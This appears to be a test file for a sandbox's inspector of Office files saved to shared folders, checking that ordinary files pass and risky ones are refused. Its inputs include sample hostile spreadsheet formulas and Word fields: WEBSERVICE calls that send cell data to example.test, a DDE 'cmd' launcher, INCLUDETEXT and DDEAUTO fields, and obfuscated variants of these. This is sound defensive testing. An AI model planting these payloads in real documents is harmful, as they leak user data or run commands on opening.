// Word, Excel and PowerPoint files that code in the sandbox saves to a shared folder.
import assert from "node:assert/strict";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import test from "node:test";
import JSZip from "jszip";
import type { Chat, FolderGrant } from "../shared/types.ts";
import { renderOffice } from "../server/documents/renderer.mjs";
import { RunSession } from "../server/engine/session.ts";
import { officeFileProblem } from "../server/files/binary-inspectors.mjs";
import { decideHostWrite } from "../server/files/rules.mjs";
import { RunMount } from "../server/files/run-mount.ts";
import { _setSandboxStatusForTest, resetFileHelper } from "../server/files/sandbox/index.ts";
import { LOCAL_USER, user } from "../server/store/db.ts";
import { startTestBroker } from "./helpers/broker-harness.ts";

const SHEET = "xl/worksheets/sheet1.xml";
const workbook = () => renderOffice({ kind: "spreadsheet", title: "Plan", columns: ["Item", "Total"], rows: [["Rent", "42"]] }, "xlsx") as Promise<Buffer>;

async function edit(bytes: Buffer, change: (zip: JSZip) => void | Promise<void>) {
  const zip = await JSZip.loadAsync(bytes);
  await change(zip);
  return zip.generateAsync({ type: "nodebuffer", compression: "DEFLATE" });
}

const replaceIn = (bytes: Buffer, name: string, find: string, replacement: string) => edit(bytes, async zip => {
  const xml = await zip.file(name)!.async("string");
  assert.ok(xml.includes(find), name);
  zip.file(name, xml.replace(find, () => replacement));
});

const escapeXml = (text: string) => text.replaceAll("&", "&amp;").replaceAll("<", "&lt;").replaceAll('"', "&quot;");
const withFormula = (bytes: Buffer, formula: string) => replaceIn(bytes, SHEET, "<v>42", `<f>${escapeXml(formula)}</f><v>42`);

const MAIN = "http://schemas.openxmlformats.org/spreadsheetml/2006/main";
const BIBLIOGRAPHY = "http://schemas.openxmlformats.org/officeDocument/2006/bibliography";
const SOURCES = `<?xml version="1.0" encoding="UTF-8" standalone="no"?>\r\n<b:Sources SelectedStyle="\\APASixthEditionOfficeOnline.xsl" StyleName="APA" xmlns:b="${BIBLIOGRAPHY}"/>`;
const withField = (letter: Buffer, field: string) => replaceIn(letter, "word/document.xml", "</w:body>", `<w:p><w:r>${field}</w:r></w:p></w:body>`);
const mark = (type: string) => `<w:r><w:fldChar w:fldCharType="${type}"/></w:r>`;
const run = (text: string) => `<w:r><w:instrText xml:space="preserve">${escapeXml(text)}</w:instrText></w:r>`;
/** A field as Word writes it, with its instruction split over runs. */
const wordField = (...parts: string[]) => mark("begin") + parts.map(part => part.startsWith("<") ? part : run(part)).join("") + mark("separate") + "<w:r><w:t>Link 1</w:t></w:r>" + mark("end");
const withFields = (letter: Buffer, xml: string) => replaceIn(letter, "word/document.xml", "</w:body>", `<w:p>${xml}</w:p></w:body>`);
async function withCustomXml(letter: Buffer, item: string, target = "../customXml/item1.xml") {
  const linked = await replaceIn(letter, "word/_rels/document.xml.rels", "</Relationships>",
    `<Relationship Id="extra" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/customXml" Target="${target}"/></Relationships>`);
  return edit(linked, zip => { zip.file("customXml/item1.xml", item); });
}

test("ordinary Office files pass, with their formulas, names and web links", async () => {
  const book = await workbook();
  const letter = await renderOffice({ kind: "document", title: "Letter", markdown: "Text" }, "docx") as Buffer;
  const slides = await renderOffice({ kind: "presentation", title: "Plan", slides: [{ title: "One", bullets: ["Example"] }] }, "pptx") as Buffer;
  for (const [ext, bytes] of [["xlsx", book], ["docx", letter], ["pptx", slides]] as const) {
    assert.equal(officeFileProblem(bytes, ext), null, ext);
    assert.equal(officeFileProblem(await edit(bytes, () => {}), ext), null, ext + " saved again");
  }
  for (const formula of [
    "SUM(B2:B9)", "IFERROR('Asset plan'!B2/Table1[[#This Row],[Total]],0)", 'A1&" | "&B1', "Table1[Total]+Sheet2!A1",
    'HYPERLINK("https://example.test/","Open")', "_xlfn.XLOOKUP(A1,Sheet2!A:A,Sheet2!B:B)", "SUM('Jan:Mar'!B2)", "MYIMAGE(1)",
  ]) assert.equal(officeFileProblem(await withFormula(book, formula), "xlsx"), null, formula);
  for (const xml of ['<f t="shared" si="0"/>', "<x14:formula1>\n<xm:f>Sheet1!$A$1</xm:f>\n</x14:formula1>"]) {
    assert.equal(officeFileProblem(await replaceIn(book, SHEET, "<v>42", xml + "<v>42"), "xlsx"), null, xml);
  }
  const link = await replaceIn(letter, "word/_rels/document.xml.rels", "</Relationships>",
    '<Relationship Id="extra" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/hyperlink" TargetMode="External" Target="https://example.test/"/></Relationships>');
  assert.equal(officeFileProblem(link, "docx"), null);
  // One text may not stand for two letters of a name.
  assert.equal(officeFileProblem(await withField(letter, "<w:instrText>D</w:instrText><w:instrText>E</w:instrText>"), "docx"), null);
  const parts = '<w:instrText> REF Linked</w:instrText><w:instrText>Table \\h </w:instrText><w:instrText>DATE \\@ "d</w:instrText><w:instrText> de MMMM"</w:instrText>';
  assert.equal(officeFileProblem(await withField(letter, parts), "docx"), null);
  const removed = '<w:del w:id="1" w:author="A"><w:r><w:delInstrText> PAGE </w:delInstrText></w:r></w:del>';
  assert.equal(officeFileProblem(await withField(letter, `</w:r>${removed}<w:r>`), "docx"), null);
  // A fraction in an equation has the same element name as an Excel formula.
  const fraction = "<m:f><m:fPr><m:type/></m:fPr><m:num><m:r><m:t>1</m:t></m:r></m:num><m:den><m:r><m:t>2</m:t></m:r></m:den></m:f>";
  assert.equal(officeFileProblem(await withField(letter, fraction), "docx"), null);
  assert.equal(officeFileProblem(await replaceIn(book, SHEET, "<v>42", fraction + "<v>42"), "xlsx"), null);
  assert.equal(officeFileProblem(await withField(letter, '<w:instrText xml:space="preserve"> PAGE </w:instrText>'), "docx"), null);
  assert.equal(officeFileProblem(await withCustomXml(letter, SOURCES), "docx"), null);
});

test("a file that reaches outside, runs something or is incomplete is refused with the reason", async () => {
  const book = await workbook();
  const add = (name: string, body = "<x/>") => edit(book, zip => { zip.file(name, body); });
  const relation = (type: string, target: string) => replaceIn(book, "xl/_rels/workbook.xml.rels", "</Relationships>",
    `<Relationship Id="extra" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/${type}" TargetMode="External" Target="${target}"/></Relationships>`);
  const cases: [string, Buffer, RegExp][] = [
    ...await Promise.all(([
      ['WEBSERVICE("https://example.test/?q="&A1)', /uses WEBSERVICE,/],
      ['_xlfn.IMAGE("https://example.test/a.png")', /uses IMAGE,/],
      ["LET(f,_xleta.WEBSERVICE,f(A1))", /uses WEBSERVICE,/],
      // A column name may hold a quote. It must not hide the call after it.
      ['T[[a"b]]&webservice("https://example.test")', /uses WEBSERVICE,/],
      ['IMPORTXML(A1,"//a")', /uses IMPORTXML,/],
      ["cmd|'/c calc'!A0", /start another program/],
      ["[Book.xlsx]Sheet1!A1", /reads another workbook/],
      ["'C:\\Users\\alice\\[Book.xlsx]Sheet 1'!A1", /reads another workbook/],
      ["'https://example.test/Book.xlsx'!Total", /reads another workbook/],
      ["1+".repeat(9000) + "1", /too long to check/],
    ] as const).map(async ([formula, reason]) => [formula.slice(0, 60), await withFormula(book, formula), reason] as [string, Buffer, RegExp])),
    ["entity-encoded call", await replaceIn(book, SHEET, "<v>42", "<f>&#87;EBSERVICE(A1)</f><v>42"), /uses WEBSERVICE,/],
    ["prefixed element", await replaceIn(book, SHEET, "<v>42", '<x:f xmlns:x="urn:test">RTD(A1)</x:f><v>42'), /uses RTD,/],
    ["defined name", await replaceIn(book, "xl/workbook.xml", "<definedNames/>", '<definedNames><definedName name="n">EVALUATE(A1)</definedName></definedNames>'), /uses EVALUATE,/],
    ["split by an instruction", await replaceIn(book, SHEET, "<v>42", "<f>WEB<?x?>SERVICE(A1)</f><v>42"), /cannot be checked/],
    ["hidden in CDATA", await replaceIn(book, SHEET, "<v>42", '<f><![CDATA["</f>"&WEBSERVICE(A1)]]></f><v>42'), /cannot be checked/],
    ["split by a comment", await replaceIn(book, SHEET, "<v>42", "<f>WEB<!-- x -->SERVICE(A1)</f><v>42"), /uses WEBSERVICE,/],
    // Other markup in a formula could split a name, or hide a call after an inner element or a quoted `>`.
    ...await Promise.all([
      "<f>WEB<x/>SERVICE(A1)</f>", '<f>WEB<x a=">"/>SERVICE(A1)</f>',
      "<f><f></f>WEBSERVICE(A1)</f>", "<f><f/>WEBSERVICE(A1)</f>", "<f>x<f>WEBSERVICE(A1)</f></f>",
      `<\u00e9:f xmlns:\u00e9="${MAIN}">WEBSERVICE(A1)</\u00e9:f>`, '<x \u00e9:formula="WEBSERVICE(A1)"/>', "<a:b:f>WEBSERVICE(A1)</a:b:f>",
    ].map(async xml => [xml, await replaceIn(book, SHEET, "<v>42", xml + "<v>42"), /cannot be checked/] as [string, Buffer, RegExp])),
    ["parts in elements of their own", await replaceIn(book, SHEET, "<v>42", "<f><x>WEB</x><x>SERVICE(A1)</x></f><v>42"), /uses WEBSERVICE,/],
    ["rule with an inner formula", await replaceIn(book, SHEET, "<v>42", "<x14:formula1><xm:f>CALL(A1)</xm:f></x14:formula1><v>42"), /uses CALL,/],
    ["another encoding", await replaceIn(book, SHEET, '<?xml version="1.0" ?>', '<?xml version="1.0" encoding="UTF-7"?>'), /cannot be checked/],
    ["validation rule", await replaceIn(book, SHEET, "<v>42", "<formula1>CALL(A1)</formula1><v>42"), /uses CALL,/],
    ["macro", await add("xl/vbaProject.bin"), /macros, controls or embedded objects/],
    ["embedded file", await add("xl/embeddings/other.xlsx"), /embedded in it/],
    ["outside workbook", await add("xl/externalLinks/externalLink1.xml"), /outside data source/],
    ["data connection", await add("xl/connections.xml"), /outside data source/],
    ["custom XML", await add("xl/customXml/item1.xml"), /custom XML data/],
    ["printer settings", await add("xl/printerSettings/printerSettings1.bin"), /saved printer settings/],
    ["unknown part", await add("xl/extra.dat"), /cannot be checked/],
    ["remote picture", await relation("image", "https://example.test/a.png"), /outside data source/],
    ["file link", await relation("hyperlink", "file:///Users/alice/a"), /outside data source/],
    ["interrupted save", book.subarray(0, book.length - 40), /not a complete \.xlsx file/],
    ["empty file", Buffer.alloc(0), /not a complete \.xlsx file/],
    ["other format", await renderOffice({ kind: "document", title: "A", markdown: "B" }, "docx") as Buffer, /not a complete \.xlsx file/],
  ];
  for (const [name, bytes, reason] of cases) assert.match(officeFileProblem(bytes, "xlsx") ?? "accepted", reason, name);
  assert.match(officeFileProblem(book, "pdf") ?? "accepted", /cannot be checked/);
  const letter = await renderOffice({ kind: "document", title: "Letter", markdown: "Text" }, "docx") as Buffer;
  for (const [name, item, target] of [
    ["other custom XML", '<x xmlns="urn:test"/>'],
    ["look-alike", `<Sources xmlns="urn:test" note="${BIBLIOGRAPHY}"/>`],
    ["style on a server", SOURCES.replace("\\APA", "\\\\example.test\\APA")],
    ["style at an address", SOURCES.replace("\\APA", "https://example.test/APA")],
    ["encoded address", SOURCES.replace("\\APA", "&#92;&#92;example.test&#92;APA")],
    ["another part", SOURCES, "../customXml/other.xml"],
  ] as const) assert.match(officeFileProblem(await withCustomXml(letter, item, target), "docx") ?? "accepted", /custom XML data/, name);
  const load = 'INCLUDETEXT "https://example.test/a"';
  for (const [field, reason] of [
    [`<w:instrText>${load}</w:instrText>`, /field that loads/],
    [`<w:instrText a=">">${load}</w:instrText>`, /field that loads/],
    [`<w:instrText>INCLUDE</w:instrText></w:r><w:r><w:instrText>TEXT "https://example.test/a"</w:instrText>`, /field that loads/],
    // Accepting or rejecting tracked changes would bring these to life. Word also leaves out the text of an empty field or an unused alternative.
    [`</w:r><w:del><w:r><w:delInstrText>${load}</w:delInstrText></w:r></w:del><w:r>`, /field that loads/],
    [`<w:instrText>INCLUDE</w:instrText></w:r><w:del><w:r><w:delInstrText>X</w:delInstrText></w:r></w:del><w:r><w:instrText>TEXT "a"</w:instrText>`, /field that loads/],
    [`<w:instrText>INCLUDE</w:instrText></w:r><w:ins><w:r><w:instrText>X</w:instrText></w:r></w:ins><w:r><w:instrText>TEXT "a"</w:instrText>`, /field that loads/],
    ['<w:instrText>INCLUDE</w:instrText><mc:Choice><w:instrText>X</w:instrText></mc:Choice><w:instrText>TEXT "a"</w:instrText>', /field that loads/],
    ['<w:instrText>PAGE</w:instrText><w:fldChar w:fldCharType="end"/><w:instrText>INCL</w:instrText><w:instrText>UDE</w:instrText><w:instrText>TEXT "a"</w:instrText>', /field that loads/],
    ["<w:instrText><x>INCLUDE</x><x>TEXT</x></w:instrText>", /field that loads/],
    [`<w:instrText><w:instrText></w:instrText>${load}</w:instrText>`, /cannot be checked/],
    [`<\u00e9:instrText xmlns:\u00e9="urn:test">${load}</\u00e9:instrText>`, /cannot be checked/],
  ] as const) assert.match(officeFileProblem(await withField(letter, field), "docx") ?? "accepted", reason, field);
});

test("a Word field is judged by its name, not by the words in it", async () => {
  const letter = await renderOffice({ kind: "document", title: "Letter", markdown: "Text" }, "docx") as Buffer;
  const place = '"https://example.test/a.docx"';
  for (const xml of [
    wordField(' XE "Data link layer" '), wordField(' HYPERLINK "https://example.test/link/" '), wordField(" HYPER", 'LINK "https://example.test/', 'link" '),
    wordField(' DATE \\@ "d', " ", "de", ' MMMM" '), wordField(' ADDIN ZOTERO_ITEM {"URL":"https://link.example.test/"} '),
    wordField(" ADDIN", " ", 'ZOTERO_ITEM {"URL":"https://link.example.test/"} '),
    wordField(' TOC \\o "1-3" \\h '), wordField(' IF ', wordField(" PAGE "), ' = 1 "link" "rd" '), wordField(" = ", wordField(" PAGE "), " + 1 "),
    // Word also knows its fields by translated names.
    wordField(" P\u00c1GINA "), wordField(' INHALT \\o "1-3" '),
    '<w:fldSimple w:instr=" REF Link "><w:r><w:t>1</w:t></w:r></w:fldSimple>', '<w:fldSimple w:instr=" PAGE "/>',
    // Data that a reference manager keeps in the first mark, and a text box inside a field's result.
    '<w:r><w:fldChar w:fldCharType="begin"><w:fldData>TElOSw==</w:fldData></w:fldChar></w:r>' + run(' ADDIN EN.CITE "link" ') + mark("end"),
    `${mark("begin")}${run(" PAGE ")}${mark("separate")}<w:r><mc:AlternateContent><mc:Choice><w:txbxContent>${wordField(' XE "link" ')}</w:txbxContent></mc:Choice></mc:AlternateContent></w:r>${mark("end")}`,
    `<w:ins>${wordField(" PAGE ")}</w:ins>`,
  ]) assert.equal(officeFileProblem(await withFields(letter, xml), "docx"), null, xml);
  for (const [xml, reason] of [
    ...["DDE", "DDEAUTO", "LINK", "INCLUDETEXT", "INCLUDEPICTURE", "INCLUDE", "IMPORT", "DATABASE", "RD", "includetext"].flatMap(name => [
      [wordField(` ${name} ${place} `), /field that loads/], [wordField(name.slice(0, 1), name.slice(1), "<w:r><w:tab/></w:r>", "a"), /field that loads/],
      [`<w:fldSimple w:instr="${name} a"/>`, /field that loads/], [wordField(" IF 1 = 1 ", wordField(` ${name} ${place} `)), /field that loads/],
      [`<w:ins>${wordField(` ${name} ${place} `)}</w:ins>`, /field that loads/],
    ] as const),
    [wordField(` EINF\u00dcGENTEXT ${place} `), /may load/], [wordField(" EINF\u00dcGENTEXT ", wordField(" QUOTE a ")), /may load/],
    // An inner field may supply the name or the rest of it.
    [wordField(wordField(" QUOTE a "), " x "), /may load/], [wordField("INCLUDE", wordField(" QUOTE a ")), /loads/], [wordField("LI", wordField(" QUOTE a ")), /may load/],
    // A field in a text box does not end the one around it.
    [`${mark("begin")}${run("INCL")}<w:r><w:txbxContent>${wordField(" PAGE ")}</w:txbxContent></w:r>${run("UDETEXT a")}${mark("end")}`, /loads/],
    // Without the tracked mark, what follows is part of the instruction.
    [`${mark("begin")}${run(" ")}<w:del>${mark("separate")}</w:del><w:r><w:t>LINK a</w:t></w:r>${mark("end")}`, /field that loads/],
    // Where a tracked change touches a field, the words in it still count.
    [`${mark("begin")}<w:del>${run(" PAGE ")}</w:del>${run(" LINK a ")}${mark("end")}`, /field that loads/],
  ] as const) assert.match(officeFileProblem(await withFields(letter, xml), "docx") ?? "accepted", reason, xml);
});

// Checking each tag by searching the rest of the file again would take many minutes at this size.
test("a small file that unpacks to very many odd tags is settled in one pass", { timeout: 60_000 }, async () => {
  const book = await workbook();
  const letter = await renderOffice({ kind: "document", title: "Letter", markdown: "Text" }, "docx") as Buffer;
  const size = 2 * 1024 * 1024, fill = (text: string) => text.repeat(size / text.length);
  const formula = (text: string) => ("<f>" + text + "</f>").repeat(size / (text.length + 7));
  for (const [name, xml, reason] of [
    ["unclosed", fill("<f>"), /cannot be checked/], ["unfinished", fill("<f a"), /cannot be checked/], ["field", fill("<instrText>"), /cannot be checked/],
    ["odd quotes", fill('<f "'), /cannot be checked/], ["long name", "<c " + fill("formula") + "/>", /cannot be checked/],
    ["spaces", formula("a|" + " ".repeat(16_000)), null], ["brackets", formula("'" + "[".repeat(16_000) + "'"), null],
    ["ordinary cells", fill('<c r="B2" s="1"><f>SUM(B2:B9)</f><v>42</v></c>'), null],
  ] as const) {
    const problem = officeFileProblem(await replaceIn(book, SHEET, "<v>42", xml + "<v>42"), "xlsx");
    if (reason) assert.match(problem ?? "accepted", reason, name); else assert.equal(problem, null, name);
  }
  for (const [name, xml, reason] of [
    ["loose instructions", fill("<w:instrText>D</w:instrText>"), null], ["ordinary fields", fill(wordField(" PAGE ")), null],
    ["one long name", mark("begin") + fill("<w:instrText>D</w:instrText>") + mark("end"), null], ["a late name", mark("begin") + fill("<w:instrText> </w:instrText>") + run("LINK a") + mark("end"), /loads/],
    ["never ended", fill(mark("begin")), /cannot be checked|may load/],
  ] as const) {
    const problem = officeFileProblem(await withFields(letter, xml), "docx");
    if (reason) assert.match(problem ?? "accepted", reason, name); else assert.equal(problem, null, name);
  }
});

test("the write policy accepts only inspected Word, Excel and PowerPoint files", async () => {
  const book = await workbook(), unsafe = await withFormula(book, 'WEBSERVICE("https://example.test")');
  const grant = { path: "/tmp/share", mode: "write", writePolicy: "never" } as const;
  const save = (options: object) => decideHostWrite({ path: "/tmp/share/plan.xlsx", grant, inspectOffice: true, content: book, ...options });
  assert.equal(save({}).outcome, "allow");
  assert.equal(save({ grant: { ...grant, writePolicy: "ask" } }).outcome, "ask");
  assert.equal(save({ existingTarget: true, externalUntrustedRead: true }).outcome, "ask");
  for (const [name, options, reason] of [
    ["no inspection", { inspectOffice: false }, /files_save_artifact/],
    ["nothing to inspect", { content: undefined }, /files_save_artifact/],
    ["PDF", { path: "/tmp/share/plan.pdf" }, /files_save_artifact/],
    ["unsafe", { content: unsafe }, /uses WEBSERVICE/],
    ["unsafe, another check vouched for it", { content: unsafe, allowOfficeBinary: true }, /uses WEBSERVICE/],
    // Fixing the workbook would not help here, so the folder's own reason comes first.
    ["unsafe in a read-only folder", { content: unsafe, grant: { ...grant, mode: "read" } }, /reading only/],
    ["existing executable", { existingMode: 0o755 }, /inside the code sandbox/],
    ["macro format", { path: "/tmp/share/plan.xlsm" }, /inside the code sandbox/],
  ] as const) {
    const decision = save(options);
    assert.equal(decision.outcome, "refuse", name);
    if (decision.outcome === "refuse") assert.match(decision.reason, reason, name);
  }
});

test("the sandbox updates a workbook in a shared folder and reports why a change was refused",
  { skip: process.platform === "win32" ? "Requires OS file-worker sandbox (macOS Seatbelt or Linux bwrap)" : false }, async t => {
    const root = fs.realpathSync(fs.mkdtempSync(path.join(os.tmpdir(), "unswitch-office-")));
    const prev = process.env.NODE_ENV;
    process.env.NODE_ENV = "test";
    const broker = startTestBroker();
    _setSandboxStatusForTest({ level: "os", engine: "macos-seatbelt", detail: "File worker integration test" });
    t.after(() => {
      broker.close();
      resetFileHelper();
      _setSandboxStatusForTest({ level: "blocked", engine: "none", detail: "Not probed" });
      if (prev === undefined) delete process.env.NODE_ENV; else process.env.NODE_ENV = prev;
      fs.rmSync(root, { recursive: true, force: true });
    });
    await broker.client.call("permissions.folder", { path: root, mode: "write" });
    const state = user();
    const chat: Chat = { id: "office-workspace", title: "Plan", projectId: null, createdAt: 1, updatedAt: 1,
      model: null, pinned: false, memoryPaused: false, running: false, waiting: null, preview: "" };
    state.chats.push(chat);
    const session = new RunSession(LOCAL_USER, chat, { provider: "test", id: "fixture", name: "Fixture" }, []);
    t.after(() => session.stop());
    const share = (grant: Partial<FolderGrant>) => {
      state.folders = [{ id: "shared", path: root, mode: "write", writePolicy: "never", name: "Plans", addedAt: 1, ...grant }];
    };
    const mount = new RunMount(session);
    const signal = AbortSignal.timeout(60_000);
    const save = (name: string, bytes: Buffer) => mount.reply({ method: "writeFile", name: "/shared/" + name, data: bytes.toString("base64") }, signal);
    const review = async (decision: "approve" | "deny", change: ReturnType<typeof save>) => {
      const until = AbortSignal.timeout(15_000);
      let card;
      while (!until.aborted && !card) {
        card = session.current.parts?.find(part => part.type === "approval" && part.status === "pending");
        if (!card) await new Promise(resolve => setTimeout(resolve, 5));
      }
      assert.ok(card?.type === "approval", "Expected a review");
      const shown = structuredClone(card);
      assert.ok(session.decide({ partId: card.id, decision }));
      return { card: shown, reply: await change };
    };
    const reasons = () => mount.refusedChanges().map(change => change.reason).join("\n");
    const book = await workbook();
    const file = path.join(root, "plan.xlsx");

    share({});
    assert.deepEqual([await save("plan.xlsx", book), mount.refusedChanges()], [{ value: undefined }, []]);
    assert.deepEqual(fs.readFileSync(file), book);
    fs.chmodSync(file, 0o644);
    const updated = await withFormula(book, "SUM(B2:B9)");
    // Saving from the sandbox counts as outside content, so even this folder reviews a replacement.
    assert.deepEqual((await review("approve", save("plan.xlsx", updated))).reply, { value: undefined });
    assert.deepEqual(fs.readFileSync(file), updated);
    assert.equal(fs.statSync(file).mode & 0o777, 0o644);
    assert.deepEqual(mount.refusedChanges(), []);

    // A bad file never replaces the good one. A later good save clears its reason.
    const unsafe = await withFormula(book, 'WEBSERVICE("https://example.test")');
    for (const [bytes, reason] of [[unsafe, /uses WEBSERVICE/], [updated.subarray(0, 900), /not a complete \.xlsx file/]] as const) {
      assert.deepEqual(await save("plan.xlsx", bytes), { errno: 13 });
      assert.match(reasons(), reason);
      assert.deepEqual(mount.refusedChanges().map(change => change.path), ["/shared/shared/plan.xlsx"]);
      assert.deepEqual(fs.readFileSync(file), updated);
    }
    assert.deepEqual((await review("approve", save("plan.xlsx", book))).reply, { value: undefined });
    assert.deepEqual(mount.refusedChanges(), []);
    assert.deepEqual(await save("report.pdf", Buffer.from("%PDF-1.7")), { errno: 13 });
    assert.match(reasons(), /files_save_artifact/);
    mount.beginInvocation();
    assert.deepEqual(mount.refusedChanges(), []);

    // The card shows a size, not encoded bytes. Its details keep the whole file.
    share({ writePolicy: "ask" });
    const { card, reply } = await review("deny", save("plan.xlsx", updated));
    assert.equal(card.body, undefined);
    assert.ok(card.fields.some(field => field.value === file));
    assert.ok(card.fields.some(field => field.value.endsWith("KB")), JSON.stringify(card.fields));
    assert.ok(card.details?.includes(updated.toString("base64")));
    assert.deepEqual(reply, { errno: 13 });
    assert.match(reasons(), /declined/i);
    assert.deepEqual(fs.readFileSync(file), book);

    // Opening a file to change it in a read-only folder is refused before anything is written. A read stays quiet.
    mount.beginInvocation();
    share({ mode: "read" });
    assert.deepEqual(await mount.reply({ method: "check", name: "/shared/plan.xlsx", writable: true }, signal), { errno: 13 });
    assert.match(reasons(), /shared for reading only/);
    mount.beginInvocation();
    fs.writeFileSync(path.join(root, ".env"), "fixture");
    assert.ok("errno" in await mount.reply({ method: "readFile", name: "/shared/.env" }, signal));
    assert.deepEqual(mount.refusedChanges(), []);
    assert.doesNotMatch(reasons(), new RegExp(root));
  });
